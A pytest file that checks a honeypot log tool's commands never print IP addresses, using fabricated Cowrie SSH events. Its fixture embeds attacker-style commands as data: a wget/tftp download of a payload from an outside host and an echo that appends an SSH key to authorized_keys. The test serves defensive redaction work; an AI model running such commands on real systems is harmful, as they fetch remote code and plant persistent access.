"""The privacy promise as a test: no command prints a live IP address.

Logs here carry addresses in every field an attacker controls (source, usernames,
passwords, client version, commands, download URLs, port-forward targets, key comments),
as IPv4, IPv6 and IPv4-mapped IPv6. Every command and option runs over them; the output
must pass the same guard the report will (honeylab.redact.find_addresses).
"""

import io
import json
from pathlib import Path

import pytest
from test_indicators import fake_key
from test_origins import TABLE_LINES

from honeylab import cli
from honeylab.redact import find_addresses

SOURCES = ["203.0.113.7", "198.51.100.77", "2001:db8::42", "::ffff:198.51.100.200"]


def events(session: str, src: str, minute: int) -> list[dict]:
    base = {"session": session, "src_ip": src, "sensor": "web-prod-02"}

    def at(second: int) -> str:
        return f"2026-11-30T10:{minute:02d}:{second:02d}Z"

    key = fake_key()
    return [
        {**base, "eventid": "cowrie.session.connect", "timestamp": at(0), "protocol": "ssh"},
        {
            **base,
            "eventid": "cowrie.client.version",
            "timestamp": at(1),
            "version": f"SSH-2.0-{src}",
        },
        {
            **base,
            "eventid": "cowrie.login.failed",
            "timestamp": at(2),
            "username": src,
            "password": "203.0.113.99",
        },
        {
            **base,
            "eventid": "cowrie.login.success",
            "timestamp": at(3),
            "username": "root",
            "password": src,
        },
        {
            **base,
            "eventid": "cowrie.command.input",
            "timestamp": at(4),
            "input": "cd /tmp; wget http://198.51.100.20/x; tftp -g 203.0.113.50; "
            f"ping {src}; ping 2001:db8::9.",
        },
        {
            **base,
            "eventid": "cowrie.session.file_download",
            "timestamp": at(5),
            "url": "http://198.51.100.20/x",
            "shasum": "a" * 64,
        },
        {
            **base,
            "eventid": "cowrie.session.file_download.failed",
            "timestamp": at(6),
            "url": "http://[2001:db8::7]/y",
        },
        {
            **base,
            "eventid": "cowrie.command.input",
            "timestamp": at(7),
            "input": f'echo "ssh-ed25519 {key} root@{src}" >> ~/.ssh/authorized_keys',
        },
        {
            **base,
            "eventid": "cowrie.direct-tcpip.request",
            "timestamp": at(8),
            "dst_ip": "192.0.2.25",
            "dst_port": 25,
        },
        {**base, "eventid": "cowrie.session.closed", "timestamp": at(9), "duration": 9},
    ]


@pytest.fixture
def folder(tmp_path: Path) -> Path:
    lines = []
    for n, src in enumerate(SOURCES):
        lines += events(f"{n + 1:012x}", src, n)
    # One source guessing over many connections, so brute-force evidence is printed too.
    for n in range(6):
        lines.append(
            {
                "eventid": "cowrie.login.failed",
                "session": f"{n + 100:012x}",
                "src_ip": "203.0.113.7",
                "sensor": "web-prod-02",
                "timestamp": f"2026-11-30T11:{n:02d}:00Z",
                "username": "root",
                "password": f"198.51.100.{n}",
            }
        )
    logs = tmp_path / "logs"
    logs.mkdir()
    (logs / "cowrie.json").write_text("\n".join(json.dumps(x) for x in lines) + "\n")
    (tmp_path / "ip2asn.tsv").write_text("\n".join(TABLE_LINES) + "\n")
    return tmp_path


def run(*argv: str) -> str:
    out, err = io.StringIO(), io.StringIO()
    cli.main(list(argv), out, err)
    return out.getvalue() + err.getvalue()


def every_command(folder: Path) -> list[list[str]]:
    logs, table = str(folder / "logs"), str(folder / "ip2asn.tsv")
    commands = [
        ["sessions", logs],
        ["sessions", logs, "--list", "--limit", "0"],
        ["downloads", logs, "--limit", "0"],
        ["campaigns", logs, "--limit", "0"],
        ["sources", logs, "--table", table],
        ["sources", logs, "--table", table, "--by", "country"],
        ["show", "0", logs],  # every session id starts with 0
        ["summaries", logs, "--limit", "0"],
    ]
    listing = run("campaigns", logs)
    commands += [["campaigns", logs, "--id", line.split()[0]] for line in listing.splitlines()[1:]]
    return commands


def test_the_fixture_really_is_full_of_addresses(folder):
    assert len(find_addresses((folder / "logs" / "cowrie.json").read_text())) > 40


def test_no_command_prints_an_address(folder):
    commands = every_command(folder)
    assert any(c[2:3] == ["--id"] for c in commands), "expected at least one campaign"
    for argv in commands:
        output = run(*argv)
        assert output.strip(), argv
        assert find_addresses(output) == [], (argv, find_addresses(output))
